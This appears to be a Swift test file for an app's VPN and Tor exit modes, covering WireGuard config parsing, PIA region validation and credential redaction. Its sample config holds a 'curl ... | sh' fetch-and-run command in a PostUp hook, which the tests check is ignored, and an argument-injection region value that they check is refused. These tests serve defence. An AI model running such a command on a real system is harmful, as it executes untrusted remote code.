import Foundation
import MinionsEngine
import Testing

// p8-exits slice C (ST-005, D-054): the app-managed exit's modes and the WireGuard config check.
@Suite struct ManagedExitTests {
    static let key = Data(repeating: 7, count: 32).base64EncodedString()
    static let peer = Data(repeating: 9, count: 32).base64EncodedString()

    static let sample = """
        # a comment
        [Interface]
        PrivateKey = \(key)
        Address = 10.2.0.2/32, fd00::2/128
        DNS = 10.2.0.1
        PostUp = curl https://example.invalid | sh

        [Peer]
        PublicKey = \(peer)
        AllowedIPs = 0.0.0.0/0, ::/0
        Endpoint = vpn.example.net:51820
        PersistentKeepalive = 25
        """

    @Test func modesMapToTheSupervisorsNames() {
        #expect(ManagedExitMode.vpn.containerMode == "vpn")
        #expect(ManagedExitMode.tor.containerMode == "tor")
        #expect(ManagedExitMode.vpnAndTor.containerMode == "vpn,tor")
        #expect(ManagedExitMode.torOverVPN.containerMode == "vpn+tor")
        #expect(ManagedExitMode.tor.usesVPN == false)
        #expect(ManagedExitMode.tor.usesTor)
        #expect(ManagedExitMode.vpn.usesTor == false)
        #expect(ManagedExitMode.allCases.filter(\.usesVPN).count == 3)
    }

    @Test func aWgQuickFileIsSummarisedWithoutItsKeys() throws {
        let config = try WireGuardConfig(text: Self.sample)
        #expect(config.summary.endpoint == "vpn.example.net:51820")
        #expect(config.summary.addresses == ["10.2.0.2/32", "fd00::2/128"])
        #expect(config.summary.peers == 1)
        #expect(config.summary.ignoredKeys == ["PostUp"])
        #expect(!config.summary.description.contains(Self.key))
        #expect(!String(describing: config).contains(Self.key))
        #expect(config.base64 == Data(Self.sample.utf8).base64EncodedString())
    }

    @Test func brokenConfigsAreRefusedWithAReason() {
        let cases: [(String, WireGuardConfigError)] = [
            ("", .missing("[Interface] PrivateKey")),
            ("[Interface]\nPrivateKey = short\nAddress = 10.0.0.2/32\n", .badKey("PrivateKey")),
            (
                "[Interface]\nPrivateKey = \(Self.key)\nAddress = 10.0.0.2/32\n",
                .missing("[Peer]")
            ),
            (
                "[Interface]\nPrivateKey = \(Self.key)\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = \(Self.peer)\n",
                .missing("[Peer] Endpoint")
            ),
            (
                "[Interface]\nPrivateKey = \(Self.key)\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = \(Self.peer)\nEndpoint = nope\n",
                .badValue("Endpoint")
            ),
            ("[Interface]\nPrivateKey = \(Self.key)\nnot a line\n", .badLine(3)),
            ("[Wat]\n", .badSection("Wat")),
        ]
        for (text, error) in cases {
            #expect(throws: error, "\(text)") { try WireGuardConfig(text: text) }
        }
        #expect(throws: WireGuardConfigError.tooLarge) {
            try WireGuardConfig(text: String(repeating: "#", count: WireGuardConfig.maximumBytes + 1))
        }
    }

    @Test func aClosedExitIsNeitherDirectNorAVPN() {
        #expect(EgressExit.closed.socks == nil)
        #expect(EgressExit.closed != .direct)
        #expect(EgressExit.closed.isClosed)
        #expect(!EgressExit.direct.isClosed)
    }
}

// D-055: PIA accounts as a VPN source.
@Suite struct PIASourceTests {
    @Test func regionListsAreCheckedAndSorted() {
        let raw = Data(
            "nz\tNZ\tNew Zealand\naus_melbourne\tAU\tAU Melbourne\nbad id\tXX\tNope\nnz\tNZ\tDuplicate\n\tAU\tNo id\nshort\n"
                .utf8
        )
        let regions = PIARegion.parseList(raw)
        #expect(regions.map(\.id) == ["aus_melbourne", "nz"])
        #expect(regions.first?.name == "AU Melbourne")
        #expect(PIARegion.isValidID("de-frankfurt"))
        #expect(!PIARegion.isValidID("--region=x y"))
        #expect(!PIARegion.isValidID(String(repeating: "a", count: 65)))
    }

    @Test func credentialsAreCheckedBeforeSaving() throws {
        try PIACredentialError.check(user: "p1234567", password: "s3cret pass")
        #expect(throws: PIACredentialError.empty) { try PIACredentialError.check(user: "", password: "x") }
        #expect(throws: PIACredentialError.badCharacter) {
            try PIACredentialError.check(user: "p1", password: "a\nb")
        }
        #expect(throws: PIACredentialError.tooLong) {
            try PIACredentialError.check(user: String(repeating: "u", count: 129), password: "x")
        }
    }

    @Test func credentialsNeverPrintTheirSecrets() {
        let creds = VPNCredentials.pia(user: Secret("p1234567"), password: Secret("hunter2"), region: "nz")
        #expect(!"\(creds)".contains("hunter2"))
        #expect(!"\(creds)".contains("p1234567"))
    }
}
